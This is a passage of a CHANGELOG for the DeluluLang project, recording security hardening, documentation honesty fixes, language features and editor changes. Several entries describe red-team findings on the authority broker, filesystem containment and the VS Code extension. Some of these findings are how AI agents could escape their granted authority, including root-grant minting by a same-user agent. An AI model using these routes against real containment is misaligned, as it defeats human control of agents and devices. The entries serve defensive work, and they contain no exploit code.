  path. Now: before sending a request, any unsolicited buffered output poisons the adapter and the
  command fails closed. Witnessed to fail against the old code (a two-line-per-command adapter gave
  `first=Ok second=Ok poisoned=false`) and to pass after; adapter tests 10/0 on Windows and Linux,
  runtime lib 162/0, hw-adapter / actuate / dead-man integration green, clippy clean. **NOT a
  containment break** — the envelope is still validated host-side against the grant before any byte
  reaches the adapter (`crates/delulu-runtime/src/device.rs`); this hardens reply *attribution*
  under a misbehaving adapter, matching the module's own stated rule.

#### Security — `broker rotate-key` now persists, so a restart cannot resurrect old tokens

- `delulu broker rotate-key` regenerated the lease-MAC key only in the daemon's memory and never
  rewrote `broker.key` on disk — witnessed by a byte-identical hash before and after. The daemon
  reports "outstanding lease tokens are now invalid", but a restart reloaded the old key from disk
  and re-validated every token the rotation was supposed to kill (**ROTATE-1**). The daemon now
  generates the new key and **persists it to `broker.key` (0600) BEFORE applying it in memory** — a
  rotation that cannot be made durable is not applied at all (fail-closed), so it survives a restart.
  Witnessed: `broker.key` changed after rotate on Windows and Linux where the pre-fix hashes were
  identical; new test `rotate_key_is_persisted_so_a_restart_cannot_resurrect_old_tokens`;
  delulu-broker 144/0, broker/grants/dead-man CLI green, clippy clean. `Broker::rotate_key` now
  returns the new key and `rotate_key_to` applies a caller-persisted one.

#### Conformance — DL1421 witnessed, generated reference regenerated (commit `f38d22d`)

- The full-workspace suite surfaced `DL1421` (strict root issuance) shipping without a conformance
  witness (99.7% coverage) and a drifted generated reference. Both fixed; coverage back to 100%.

### P21 cross-account boundary, tested with a real second UID, 2026-08-08

#### Security — VERIFIED: a separate OS account is a real boundary (on a POSIX filesystem)

- The DISC-1 and IPC-1/DEADMAN-1 residuals both rest on one claim — *"the boundary is a separate OS
  account"* — that had only ever been asserted (every prior test ran same-uid on one account).
  Tested now with a **real second uid** under WSL: a broker run by `user` (uid 1002) with its state
  dir on ext4 denies a separate account (`attacker`, uid 1003) on all five vectors — directory
  traversal, `broker.key` read, IPC custody op (fail-closed `DL1401`, no local-state fallback), raw
  socket connect, and `kill` — while the same-uid control succeeds on all four. Reproducible
  red-team scripts + raw transcripts: `docs/security/red-team-p21-crossaccount-2026-08-08/`.

#### Security — FINDING P21-F1: the boundary is a property of the filesystem, and silent when absent

- On a non-POSIX mount (9p/DrvFs under WSL; NFS-without-mapping, SMB, exFAT/FAT by the same
  mechanism) `chmod 0600/0700` is a **silent no-op** — a separate account read a "0600" file and the
  broker's `broker.key`. delulu could not tell, because every `set_permissions` discarded its
  result. (The broker additionally cannot bind its `AF_UNIX` socket on 9p — `ENOTSUP` — so it fails
  to serve there, but only after writing the world-readable key.) Category 7: an OS/filesystem
  property — but it is no longer *silent* (see the hardening below).

#### Security — hardening: fail closed when the filesystem can't keep secrets owner-only (mitigates P21-F1)

- Two layers, both unix-only (Windows ACL hardening remains the documented v0.8 gap):
  - **Fail-closed (pre-write).** Before writing a private key (`keygen`) or starting the broker,
    delulu probes the target directory with a throwaway non-secret file (create 0600, read the mode
    back) and **refuses** if the filesystem does not enforce owner-only permissions — so the secret is
    never written where other local users could read it. `keygen`'s refusal is overridable with
    `--dangerously-allow-insecure-perms`; the broker has **no** override (a custody daemon must not run
    with world-readable secrets, and such filesystems cannot bind its socket anyway).
  - **Warn (post-write backstop).** When a secret IS written (override, or a file-specific failure),
    delulu re-reads the achieved mode and warns if group/other bits remain.
- Applied at the two security-critical write points in the `delulu` crate: the `keygen` private key
  (`crates/delulu/src/signing.rs`) — how the DISC-1 anchor key would leak if `~/.delulu` sat on a
  Windows-mounted/network volume — and the broker state directory (`crates/delulu/src/brokerd.rs` +
  `crates/delulu/src/broker_transport.rs`, covering `broker.key` / `secrets.json` / audit). Pure,
  unit-tested predicate (`owner_only`) plus a probe test. **Witnessed:** on 9p, `keygen` and
  `broker start` now REFUSE and write nothing (previously the broker wrote a world-readable
  `broker.key` before failing to bind); on ext4 both proceed; the override proceeds with a warning
  (`docs/security/red-team-p21-crossaccount-2026-08-08/`). Windows bin 69/0 + doctor_cli 7/0 +
  evidence 3/0; Linux bin 74/0; clippy clean; Survey 0 error / 0 warning.

#### Documentation

- `docs/MATHEMATICS.md` §12 gains item 13: the verification and the filesystem dependency, recorded
  without inflating the category (a reproducible demonstration, not a proof; the guarantee stays
  category 7).
- Normalized nine drifted `file:line` citations in the 2026-08-08 red-team agent notes (paths
  corrected — one wrong crate, two wrong file — line ranges rendered as prose) so the Survey
  resolves them; provenance notes added. No claim changed.

### P20 evidence-honesty campaign, 2026-08-08

#### Documentation — FIXED: the evidence documents denied evidence that exists

- **Five statements across three documents said this project has no machine-checked proof. It has
  one, and re-running it takes 35 seconds.** `docs/QUESTIONS.md` — the page README sends an evaluator
  to — said in its *"What is NOT true, and is the honest limit"* block: *"Nothing here has been
  verified by Coq, Lean, Isabelle, or anything else."* Its Part 5 said *"No proof assistant is
  installed."* `docs/REPOSITORY_STRUCTURE.md` said `"machine-checked" is currently empty`. Each was
  false from 2026-08-04, when Lean 4.32.2 began machine-checking the higher-order fragment with
  **no axioms at all**. Verified by execution rather than by reading the record: `lean
  DeluluCore.lean` → three theorems, *"does not depend on any axioms"*, exit 0, 34.9 s.

  **Two of them contradicted their own file.** `QUESTIONS.md` Part 5 said leases and certificate
  adoption *"are not model-checked"* while line 171 of the same document reports 2,421 distinct
  states of exactly that; `REPOSITORY_STRUCTURE.md` line 293 said category 2 was empty fifteen lines
  after line 278 called `lean/DeluluCore.lean` machine checked.

  **The root cause is precise, and it is not carelessness.** Commit `f28443b` corrected this sentence
  in `README.md` **and edited both other files in the same commit** without correcting it there. The
  claim lived in five places; one was fixed. Nothing detected the other four, because — measured, not
  assumed — **`QUESTIONS.md` and `MATHEMATICS.md` are referenced by zero tests**, the only major
  documents in the repository with no freshness gate, while README, the Book, `STABILITY.md`,
  `INSTALL.md`, `for-agents.md` and `CHECKPOINT-1.0.md` all have one.

- **The correction went the *understating* way, and that is still a defect.** Two of the five also
  called model checking (category 3) and Z3 (category 1) "machine-checked evidence" — the exact
  category conflation `docs/MATHEMATICS.md` forbids, in the document that exists to tell a reader how
  strong the evidence is. Both surfaces now name the three strengths separately and say which is
  which: a bounded state space, an abstraction, and a checked derivation are not the same claim.

- **`docs/MATHEMATICS.md` §13 carried two limits that its own §5 and §7 had already retired.** The
  closing paragraph said *"the audit chain does not detect deletion"* against §5's
  `Detects truncation | 4 — FIXED`, and *"expiry trusts a clock that the target platforms routinely
  move backwards"* against §7's ratchet. Both are now stated at their true width, with the residues
  kept: an attacker who rewrites the anchor too is still not caught, and monotonicity is not
  accuracy. §12's terse *"Detected: no"* now says detected **by the chain's own links**: no.

#### Documentation — FIXED: two counts, one of which was right all along

- **`scripts/cli-sweep.sh` is 27 cases, and two of the four documents saying "22" were correct when
  written.** Measured by running it — `SWEEP OK — 27/27 cases, 0 problems` — and traced through
  history: 18 `run` + 4 inline = **22 at P17-F** (`cc4c75a`), 21 + 6 = **27 at P19** (`bc3ae10`). So
  `CHANGELOG.md` and `PROOF_CAMPAIGN.md` are dated records that were true at the time and are
  **deliberately left alone**; only the two living documents were stale.
  `CROSS_PLATFORM_VERIFICATION.md` now records both numbers and the reason, and says the number to
  trust is the one the script prints, never one copied into prose.

- **`HANDOFF.md` listed the licence as an open owner blocker.** It shipped at `42702e2` under ruling
  **D27** — `LICENSE` (Apache-2.0), `NOTICE`, `TRADEMARK.md`, `GOVERNANCE.md` — closing hardening
  finding C9. The row is removed from *"Blocked on the owner"* and the fact recorded in its place
  rather than silently deleted. Changing the licence stays owner-reserved; deciding it is done.

#### Documentation — FIXED under lead approval, inside an ENTRENCHED file

- **`docs/design/DELULU_CORE.md`'s binding honesty clause contradicted its own §9.** The Status
  block said a machine-checked proof *"is **not** claimed to exist yet"*; the §9 box 260 lines later
  is headed *"✅ The higher-order fragment IS now machine checked"* and was added at `aec3643`
  without the Status block being touched. Constitution Appendix A decision 19 makes honesty clauses
  **binding on all communication**, which makes a false binding honesty clause the worst place in
  the repository for this defect to sit.

  The file is **ENTRENCHED** — `.github/CODEOWNERS:17` reserves it to the project lead specifically,
  not any maintainer — and `delulu-survey query` reports that **before printing a single edge**,
  which is how it was caught rather than edited. **Approved by the project lead on 2026-08-08**, and
  recorded in the new `docs/design/ENTRENCHED_CHANGE_RECORD.md` with what was verified first, the
  invariant-44 entrenchment analysis, and the revert command.

  **Not an RFC, and the reason is written down rather than assumed.** `CONTRIBUTING.md` §5 scopes
  RFCs to the language core, the stability contract, or Constitution §1/§2/§5.14. This diff is
  **7 insertions and 3 deletions, entirely inside the Status block** — §1–§9 of the calculus are
  byte-identical, no rule, judgment, theorem or reduction moves, and the edit *narrows* the
  document's claim of what is unmechanized to exactly what §9 already said.

#### Added

- **`crates/delulu/tests/evidence_claims.rs` — the evidence gate.** What this repository may *say*
  about its own verification is now decided by what it *contains*. The gate reads
  `docs/design/models/` — the artifacts themselves, not a mirrored list of claims — and refuses any
  shipped document that contradicts them. It walks **every** Markdown file rather than a
  hand-maintained array, because the defect it exists to prevent is exactly a document escaping
  notice by not being listed. Three tests, and it **fails in both directions**: a document may not
  deny evidence that is on disk, *and* a machine-checked claim may not outlive the artifact backing
  it, *and* a cited `.lean`/`.tla` must exist.

  **The skip branch is the whole design, and prose markers failed at it.** A document may legally
  *quote* a false claim to record that it was corrected — `CHANGELOG.md` and `PROOF_CAMPAIGN.md`
  both do, and deleting those quotations would erase history this project keeps on purpose. The
  first draft told a quotation from an assertion using markers like *said* and *previously*, and
  **it misclassified this file's own CHANGELOG entry**, which wrote the phrase inside backticks.
  That is the repository's recurring hazard — *a scan that cannot tell a mention from a use will
  find its own explanation.* The rule is now **structural**: an occurrence is a quotation only if a
  code span, a strikethrough or a quotation mark stands open to its left, and anything unclassifiable
  is an assertion, because an honesty gate that fails open is not a gate.

  **Falsified before it was trusted, all four rows observed:** reintroducing the assertion into
  `QUESTIONS.md` goes red naming the file, line and contradicting artifact; the same phrase inside
  backticks stays green; deleting `DeluluCore.lean` turns **two** tests red at once; restoring
  returns green. A second defect was caught while writing it — the first version searched a
  lowercased line and sliced the original with that index, which `to_lowercase` can shift on any
  line containing a character whose lowercase form is a different byte length, silently corrupting
  the skip branch. Both now index the same string.

- **`docs/design/ENTRENCHED_CHANGE_RECORD.md`** — the approval log for CODEOWNERS-protected paths,
  shaped after `docs/survey/REMOVALS.md` for the same reason that file exists: the one thing you
  cannot reconstruct after the fact is **what the person doing it checked first**.

### Tier 1 iteration: `for` / `break` / `continue`, 2026-08-08 (owner-directed)

#### Language — ADDED: bounded iteration (`for x in xs`, `break`, `continue`)

- **`for <var> in <iter> { … }` iterates a `List[T]`, binding `<var>: T` to each element**, and
  **`break` / `continue`** now work — in both `for` **and** `while`, which previously could not be
  broken out of at all. This activates four keywords that had been reserved since Stage 1 (`for`,
  `in`, `break`, `continue`); the other reserved words stay reserved, with reasons now recorded in
  `token.rs` (`async`/`await` were rejected as surface syntax by Constitution decision 12; `trait`/
  `impl`/`where` have no typeclass design; `ref`/`box`/`trn` are soundness-critical rcap lattice
  extensions; `pure` is redundant with an empty row). Built end-to-end: lexer, AST, parser, the type
  & effect checker, the reference-capability pass, the tree-walking interpreter, the formatter, the
  Atlas, the LSP walk, and the VS Code grammar. The WASM backend does **not** compile loops — they
  are `DL1201`, the honest interpreter fallback, exactly as `while` already was.

- **The effect story is the important part: a `for` loop is effect-transparent.** The iteration
  itself performs nothing; the loop's row is the union of the iterable's effects and the body's,
  exactly as a `while` body's effects propagate. `delulu authority` on a program whose only effect is
  a `println` inside a `for` reports `Write` and nothing more, and a `for` over a list with a pure
  body stays **`!{}` — proved pure**. Verified through the Atlas: a function iterating a list purely
  is reported `[pure]`.

- **Two new diagnostics, each with an accepting and a rejecting conformance witness (coverage stays
  100%):** **`DL0411`** — `for` iterates something that is not a `List`; **`DL0412`** — `break` or
  `continue` outside any loop, refused rather than accepted and mishandled at run time (the gate dies
  in its `else` branch: `loop_depth == 0` is the checked case). The loop variable is scoped to the
  body alone — it does not leak past the loop the way a `let` binding would — enforced in the checker
  and in the reference-capability free-variable walk.

- **Semantics chosen deliberately.** The loop iterates a **snapshot** of the list taken when the loop
  starts, so mutating the underlying list inside the body cannot make the loop skip, repeat, or run
  forever — the iteration count is fixed up front. `break`/`continue` unwind through the interpreter's
  existing `Escape` mechanism (the same one `return` uses) and are caught by the nearest enclosing
  loop; one escaping to a function boundary is a checker bug and faults loudly rather than silently.

- **Existing programs are unaffected**, which is the load-bearing claim for a change to a frozen
  language: the core-invariance snapshot moved **only additively** (the new witness programs' own
  output; zero existing bytes changed), across 300+ recorded cases. This was owner-directed; the
  other reserved-word tiers were declined with written reasons rather than built hastily.

### P20 red team, broker & certificates, 2026-08-08

#### Security — IPC-1 + DEADMAN-1: bound the broker read (multi-agent red team of the untested surfaces)

- **Multi-agent red team** (2× Haiku 4.5 attacking, head chef holding authority and re-verifying every
  claim) of the broker IPC daemon, the device dead-man/e-stop, and the WASM host. WASM: clean
  (deny-by-default Wasmtime linker, effects host-mediated, loop refusal complete — no escape). Two real
  findings, one root cause: **no IPC read timeout**. Evidence + verdicts:
  `docs/security/red-team-surfaces-2026-08-08/`.
- **IPC-1:** the single-connection blocking serve loop had no server-side read timeout, so a same-uid
  client that connects and stalls hung the daemon indefinitely — denying every custody op, including the
  operator's e-stop revoke. **DEADMAN-1 (amplifies it):** the dead-man watchdog's authority probe used
  the unbounded `request()`, so on Unix a hung broker blocked the probe forever, stalling the watchdog
  and disabling the heartbeat park for every device — a same-uid attacker could defeat the dead-man on
  Linux (Windows already fail-closed at connect time).
- **Fix (one mechanism, both sides):** `Connection::set_read_timeout` on both transports (Unix
  `SO_RCVTIMEO`; Windows a `PeekNamedPipe` poll — still blocking std I/O, no async, no thread pool). The
  serve loop bounds each read at 5 s and drops a stalled client (fail-closed); the dead-man probe uses
  `request_timed` with a 1 s bound → a non-answering broker surfaces as `Err` → `AuthorityState::Dead` →
  the device PARKS. The automatic heartbeat dead-man is now independent of broker responsiveness on both
  platforms. Pinned + falsified (`request_timed_fails_closed_...`); Windows 15/0 + 144/0 + 66/66, Linux
  16/0 + 144/0 + integration green. **Residual (category 7):** a same-uid attacker can still churn
  connections or kill the daemon — the *indefinite* hang is what's closed; run untrusted agents as a
  separate OS user.

#### Security — DISC-1: opt-in anchor-verified root issuance (a same-user vulnerability, mitigated not "fixed")

- **Discovered + proven:** the Guard gates *delegated* grants but not **root** creation, and unsigned
  root issuance (`ReqBody::Issue`, reached by `grants delegate` auto-root and `run --grant`) is ungated
  and headless — so a same-OS-user process (a compromised or autonomous AI agent) can mint a root and
  command a Guard-**sealed** device. Executable proof and the full threat model:
  `docs/design/ROOT_ISSUANCE_TRUST_BOUNDARY.md`, `docs/security/red-team-disc1-root-issuance-2026-08-08/`.
- **Shipped as an OPT-IN security-migration experiment** (`broker start --require-anchored-roots
  <anchor-pubkey-hex>`): in strict mode a root may enter ONLY by adopting a certificate that verifies
  against the pinned anchor; unsigned issuance is refused with a new `DL1421`, and `adopt`/`renew` pin
  the configured anchor so a same-uid client cannot substitute its own. `issue()` is now the
  `pub(crate)` primitive (reached only after verification) behind a single public `issue_root` gate —
  no path (daemon `Issue`, delegate auto-root, `run --grant`, embedded custody, library API) bypasses it.
- **Evidence, not inflated:** the broker-boundary invariant "no root exists in strict mode unless
  justified by a chain verifying against the pinned anchor" is property/differentially tested and
  **falsified** (reintroducing the unsigned hole, and removing the anchor pin, each break the suite).
  Verified live end-to-end. **Honest residual (MATHEMATICS.md category 7):** the security reduces to
  keeping the anchor private key and `root_policy.json` outside the same-uid adversary's reach — a
  deployment property. A separate OS account, or a hardware-held anchor, remains the airtight boundary.
  This is NOT "DISC-1 fixed"; making strict mode the default is a fundamental change reserved for a
  major version (migration analysis in the trust-boundary doc).

#### Security — HARDENED (findings F-CUSTODY-1, F-CUSTODY-2 from the multi-agent custody red team)

- **F-CUSTODY-1: a sealed guard class is now refused at request AND approval time, not only at use
  time.** The approval *workflow* previously minted a permit for a `sealed` class. That permit was
  inert while the rule was sealed (use-time refuses `DL1413` before any permit is consulted — the
  guarantee always held and is tested), but it would have become **effective the instant the class was
  unsealed to `guarded`, with no fresh approval** reflecting the change — a latency gap against the
  design's "sealed is not runtime-approvable; unseal first." A new `GuardPolicy::tier_for_subset` —
  the request-time dual of `tier_for_use`, mirroring its axis+effect cross-cut in *both* directions —
  now lets `guard_request` refuse a sealed subset up front and `guard_approve` refuse one at approval
  (the decisive gate: it catches a request queued while `guarded` and then sealed before approval, so
  **no permit is ever minted for a sealed class**). This does not weaken `guard_check_mint`'s rule that
  the owner may mint sealed authority directly — a minted child's *use* is still sealed-gated, whereas
  a permit exists only to lift the gate. Pinned by five focused broker tests plus an over-the-wire
  daemon test; falsified by neutering `tier_for_subset` (all four positive cases fail independently);
  verified live through the CLI (`error[DL1413]`, exit 1, for both a sealed request and the
  guarded-then-sealed approve).

- **F-CUSTODY-2: `delulu audit` defaults to the active broker's log, not the global one.**
  `audit verify|tail|query|bundle|reconcile` used `~/.delulu/audit` unconditionally, so an operator
  running an isolated broker (custom `DELULU_STATE_DIR`) who forgot `--dir` verified a *different,
  global* chain and could get a confident `ok` for an unrelated store — the same "reads the wrong
  store" class as finding C75. `default_audit_dir` now follows `DELULU_STATE_DIR` when set
  (`$DELULU_STATE_DIR/audit`, mirroring the broker's own `resolve_state_dir` + `audit_dir`), falling
  back to `~/.delulu/audit` only when no state dir is set; an explicit `--dir` still overrides both.
  Pinned by a pure-resolver unit test and verified live.

#### Security — FIXED (CRITICAL, finding P20-R4): revocation evaded by extending a revoked chain

- **An operator's revocation of an adopted federation node could be undone within the same broker
  lifetime by extending the certificate chain by one self-delegation.** Reproduced end-to-end against
  the real broker: the ground signs `A` (anchored, delegating actuator authority to the vehicle); the
  vehicle adopts `[A]` → a live local node; the operator runs `grants revoke` and the authority is
  gone; the vehicle — which holds the key `A` was delegated *to* — mints `B` as a child of `A` with
  its own key, adopts `[A, B]`, and **a fresh live node with the same `{Actuate}` authority
  reappears.** The single-adoption guard keys on the *leaf* fingerprint, and `B` is a new leaf, so it
  slipped straight past the very check whose stated purpose (cert.rs) is that "re-presenting a
  credential must not undo a revocation."

- **Root cause and fix.** The guard protected against re-presenting the *same* certificate but not a
  *longer* chain containing it. Revoking an adopted node now **retires every certificate fingerprint
  in its chain** (`revoked_adoption_fps`), and `adopt` refuses any chain that contains a retired
  fingerprint. Every extension of a revoked chain still contains the anchored root, so retiring the
  root's fingerprint stops all of them — `[A, B]`, `[A, B2]`, `[A, B, C]`, any of them. Verified:
  after the fix both extensions are refused (`DL1415`), the revocation holds, and a genuinely
  different, un-revoked credential still adopts (no over-blocking). Regression test
  `revoking_an_adopted_node_cannot_be_undone_by_extending_the_chain` was **observed to fail** when the
  new refusal is neutralized.

- **Why the model did not catch it, recorded because it matters.** The `Custody.tla` model checks
  single-adoption and even reconstructs the certificate-replay bug when `SINGLE_ADOPTION` is turned
  off — but it abstracts a credential as a single opaque object with one identity, not a **chain of
  arbitrary length**. A property about chain *extension* cannot be stated over that abstraction, so
  bounded model checking could not have found this, exactly as the Z3 order model could not see the
  antichain collapse behind F1. This was found by adversarial execution against the implementation.
  The honest scope of the fix: it closes re-adoption within a broker lifetime; a broker **restart**
  still clears the in-memory tree and the retired-fingerprint set together (documented, deliberate —
  the grant tree does not persist), and revocation still cannot cross a partition (that bound is the
  uplink lease, unchanged).

### P20 zero-trust red team, 2026-08-08

#### Language — CHANGED (narrows what compiles): type nesting is capped at 128 levels (DL0211)

- **A deeply nested type was a denial-of-service surface, and at greater depth a hard crash**
  (red-team finding P20-R3). `DL0210` caps *expression* nesting; nothing bounded a *type*. A
  signature `fn f(x: List[List[…List[Int]…]])` nested ~16,000 deep **checked clean in ~59 seconds**,
  the curve quadratic-to-cubic in depth (12k→20s, 14k→37s, 16k→59s, 18k+→hang), so a ~96 KB file made
  `delulu check` — the loop an agent runs on every edit — unresponsive for a minute. The cost is in
  the checker's type lowering, so the fix bounds depth **at parse time**, before that pass is
  reached: a new `MAX_TYPE_DEPTH = 128` guard in `parse_type` refuses deeper types with **`DL0211`**.
  Now the 16,000-deep type is refused in **2 seconds**; a 10-deep type still checks clean.

  **Falsification turned up a second, worse failure that the quadratic measurement had hidden.**
  Raising the limit to expose the test showed the parser **stack-overflowing** (`STATUS_STACK_OVERFLOW
  0xC00000FD`) on a deep-enough type — the 59-second case was merely the slow part visible on the
  CLI's explicit 512 MiB stack; a 2 MiB tooling or LSP thread crashes outright. The 128 cap closes
  both the DoS and the crash, and holds on the smallest stack, exactly as `MAX_EXPR_DEPTH` does.

  **This narrows the accepted language** — a type nested past 128 levels used to compile — which is
  why it carries a diagnostic and is recorded rather than treated as a silent fix. No hand-written or
  generated program nests a type past a handful of levels; one that needs more should name an inner
  type with a `type` alias. Witnessed by `reject/DL0211_deep_type.delulu` (conformance) and two
  falsified parser tests (the limit refuses, a 32-deep control still parses). The core-invariance
  snapshot moved **only additively** — the new witness's own output, zero existing bytes changed —
  which is the proof the language did not move for any program that already compiled. Also corrected
  while here: `DL0210`'s explain text said the cap was "1,024 levels"; it has been 128 since P17-F5.



#### Security — DOCUMENTED BOUNDARY (red-team finding P20-R1): hardlinks escape fs containment

- **A hardlink planted inside a granted directory reads and writes the file it shares content with,
  even when that content also lives outside the grant.** Observed end-to-end against the real binary:
  a grant of `fs.read=./data` read a hardlink `data/hl.txt` sharing content with `secret/flag.txt`
  (and `fs.write` clobbered it), while `../secret/…`, a **junction** (the C84 vector), an absolute
  path, a `\\?\` verbatim path, an alternate-data-stream path and an 8.3 short name were all refused
  `DL0904`. Documented, not fixed, for reasons each **measured rather than argued**: a hardlink is a
  second name for one file (not a redirection `canonicalize` can resolve, which is what C84 relies
  on), so the file genuinely resides in the grant; it is **not deliverable through a clone** (git
  stores a blob, the clone has a plain file with no link — tested); it needs an attacker who can
  already open the target; and no cheap cross-platform defense exists (POSIX cannot enumerate an
  inode's names without walking the filesystem, so a fix would make containment platform-dependent).
  Pinned as an executed characterization + C84-regression test in
  the `containment_tests` module in `crates/delulu-runtime/src/prim.rs`; full threat model in `HARDENING_CAMPAIGN.md`
  P20-R1, and the boundary is named in `docs/QUESTIONS.md` §1.7.

#### Security — VERIFIED HELD: adversarial multi-agent authority test

- **Four AI agents (2× Sonnet 5, 2× Haiku 4.5) were run as adversarial DeluluLang programmers**, each
  given a constraint the principal imposed and a mandate to exceed it; their programs were then run
  under exactly the granted authority. Verified by execution: every effect-row-laundering attempt was
  refused at compile time (six `DL0501`, and one `DL0401` — the C88 "refuse rather than assume purity"
  guard firing against a fresh higher-order attack); the IF-1 map+verify secret oracle and a
  `verify()`-hiding helper were both forced to declare `Declassify` (`DL0501`), with the honest
  version reporting `exposure: … declassifiable` in `delulu authority`. Zero ambient authority held
  throughout (every ungranted capability was `DL0703`). Recorded in `HARDENING_CAMPAIGN.md` P20.

### P19 ecosystem campaign, 2026-08-07 (editor surface)

#### Editor — FIXED: the language server never started (regression from P18)

- **The VS Code extension shipped with a language server that could not start.** `extension.js`
  registered `delulu.authority`, which a language client *also* registers on the server's behalf for
  every entry in `executeCommandProvider.commands`. `registerCommand` threw
  *"command 'delulu.authority' already exists"* from inside `client.start()`, so initialization
  failed, the queued `didOpen` was dropped, and the server was shut down — leaving syntax
  highlighting and nothing else, in every workspace. The lens now names `delulu.showAuthority` (the
  editor's command), distinct from `delulu.authority` (the server's protocol command).

  The whole suite was green throughout. `lsp_cli.rs` starts the server and speaks LSP to it, but is
  not a VS Code client and so never runs the client library's feature registration; `editor_contract.rs`
  compared command lists as source text, and reading two files cannot say what a third-party library
  does at runtime. Worse, that test asserted the *opposite* of the correct rule — it scraped the
  server's `execute_command` dispatch as though those were lens commands and required the client to
  register them — so it did not merely miss the bug, it demanded it. Both halves are fixed, and
  `editors/vscode/e2e.js` now launches a real VS Code against a real server.

#### Editor — NEW: Format Document works

- **The language server now implements `textDocument/formatting`.** `delulu fmt` has a canonical
  style, a law suite and a 100k-program gate behind it, and no editor could reach any of it: the
  server never advertised `documentFormattingProvider`, so *Format Document* was greyed out and
  `editor.formatOnSave` did nothing on `.delulu` files. It is the same `format_source` the CLI calls,
  and a test requires the two to produce byte-identical output — two formatters that drift are worse
  than one, because saving in the editor and running `delulu fmt --check` in CI would then disagree.
  An already-canonical file returns **no** edits (an edit that replaces text with itself still dirties
  the buffer), and an unparseable file returns no edits rather than an error, because format-on-save
  fires exactly when the file is mid-edit and broken. Range formatting is deliberately **not**
  advertised: the formatter's contract is over a complete parse.

#### Editor — NEW: the atlas, snippets, tasks, a problem matcher and a status bar

- **Authority atlas in a panel.** *DeluluLang: Show authority atlas* renders `delulu atlas --format
  html` beside the file — the call graph with each function's effect row on it. The generated
  document is self-contained (nothing fetched from anywhere), which is what makes it displayable at
  all; the webview is nonetheless created with scripting **disabled** and a `Content-Security-Policy`
  permitting only inline styles, because "our own binary produced it" is an argument that stops
  holding the moment someone adds a feature to that binary.
- **Snippets that carry the effect row.** A snippet emitting `fn f() { … }` without the row would
  teach people to write the declaration and discover the checker's objection afterwards.
- **Tasks** for check/build/test/fmt through `ProcessExecution` — an argument vector, never a shell —
  one per workspace folder so a multi-root workspace does not silently pick one. `fmt` is bound to
  `--check`, because a task that rewrites files when you press the build key is a surprise.
- **A `$delulu` problem matcher**, so terminal output becomes clickable Problems entries. It depends
  on every error line beginning `error:`, which is why that convention is now a test.
- **A status bar item**, so a language server that failed to start is visible rather than quiet.

#### CLI — a mistyped command now says what you meant

- **`delulu chekc` answers "did you mean `check`?"** instead of printing the name and then a hundred
  lines of usage — which answers *what happened* and buries *how to fix it* under everything the tool
  can do. The edit-distance budget scales with the length of what was typed, and the function
  **declines to guess** when nothing is close: `delulu package` (a real word for a command that does
  not exist) gets no suggestion, because a confident wrong suggestion is followed.
- **`delulu help <cmd>` now shows that command's help.** It ignored its argument and printed the full
  usage, which made the suggestion above point at something that did not work.

#### Verification — Miri was aimed at the wrong crates

- **`delulu-runtime`'s raw-pointer decoding now runs under Miri** (`miri-ffi` job). Counting `unsafe`
  in first-party sources: `delulu` 37, `delulu-runtime` 13, `delulu-diag` 2 — and **zero** in
  `delulu-atlas`, `delulu-broker`, `delulu-syntax` and `delulu-check`. Miri was running on four
  crates containing no `unsafe` at all and skipping the two holding 50 of the 54 sites, so "0 UB" was
  true and much weaker than it sounded. `validate_c_string` — a hand-rolled NUL scan with `ptr.add`
  and `from_raw_parts` — is a pure function over caller-supplied memory and needs no FFI to exercise;
  it already had tests, and nothing had ever interpreted them. They take 2.4 seconds. The detector
  was confirmed live rather than assumed: a probe reading past a 4-byte allocation was caught as
  *"at or beyond the end of the allocation of size 4 bytes"*. The FFI calls themselves stay out of
  reach — Miri cannot execute `dlopen` or Windows API calls — and that is recorded as an explicit
  assumption, not a to-do.

#### Editor — FIXED: a workspace could choose which binary the extension launched

- **`delulu.serverPath` is now `machine-overridable`.** At VS Code's default scope a repository's own
  `.vscode/settings.json` could set it, and the extension launches that path as a process the moment
  a `.delulu` file is opened — so opening a cloned repository ran a binary the repository chose, with
  no click from the user. Reproduced end-to-end in an isolated VS Code profile with trust granted (so
  that trust was not what refused): the unfixed build ran a planted executable 7 seconds after the
  folder opened, the fixed build never ran it, and nothing differed between the two packages but the
  `scope` line. `editor_contract.rs` now fails the build for any setting naming a path, binary, or
  argument list that a workspace could write.
- **The extension resolves the server to an absolute path itself.** A bare name handed to `spawn` is
  resolved by the OS, and on Windows `CreateProcess` searches the current directory before `PATH`. A
  planted `delulu.exe` was *not* executed on VS Code today, but that is the host's choice of working
  directory rather than a guarantee this extension made; the `PATH` walk now happens in
  `server-resolve.js`, under test.
- **`delulu run` and `delulu test` refuse in an untrusted workspace**, since they execute the
  workspace's own code; analysis still runs, because reading a hostile file is what a server is for.
- **A missing server now explains itself** — which binary, how many `PATH` entries were searched, and
  the two ways to fix it — with a status-bar item carrying the same state, replacing the language
  client's bare *"couldn't create connection to server"*.
- **New:** `delulu.trace.server` (`off`/`messages`/`verbose`) logs protocol traffic to the DeluluLang
  output channel.
- **`verify-package.js` no longer reports prefix-only builtins as missing packages.**
  `builtinModules` does not list `node:test`, so a shipped file requiring it was called an
  unresolvable dependency; the `node:` scheme is reserved for builtins, so the prefix is now what is
  checked. Test files no longer ship in the `.vsix` either.

### P17 proof campaign, 2026-08-03 (findings IF-1, F1–F5)

Findings live in `docs/design/PROOF_CAMPAIGN.md`. This campaign attacks the project's **claims**
rather than its implementation, so most entries below are *open findings*, not fixes. Nothing here
changes released behaviour **except P17-F5**, which narrows the accepted language — see below.

#### Authority — FIXED, and format-affecting (F1, F2, F3)

- **Path scopes are now stored in canonical form.** `⊑` is defined through `path::resolve`, which is
  not injective — `./data`, `data`, `./data/` and `.\data` are one path under four names. A relation
  defined through a non-injective function is a **preorder**, never a partial order, so the module's
  own word "lattice" was wrong about the carrier, and three findings followed from the one cause:
  the order was not antisymmetric (**F1**), `⊓` was not symmetric because the surviving spelling was
  whichever argument came first (**F2**), and one logical grant hashed two ways in the audit chain
  (**F3**). All three are closed by canonicalizing at the custody boundary — `Broker::issue`,
  `attenuate`, and `attenuate_core`. The three `#[ignore]`d, deliberately-failing tests in
  `order_laws.rs` are now **un-ignored and passing**.

  **The canonical form is an ANTICHAIN, not merely a normalized spelling**, and the earlier analysis
  did not predict that. `{"./data", "./data/sub"}` and `{"./data"}` are also mutually `⊑` while
  differing as sets, because `./data/sub` is already inside `./data`. Normalizing spellings alone
  leaves the order a preorder; the redundant elements have to go too. The Z3 model could not have
  seen this — it abstracts a dimension as a set over an opaque element type, so it cannot express
  one element subsuming another. The counterexample came from the exhaustive enumerator.

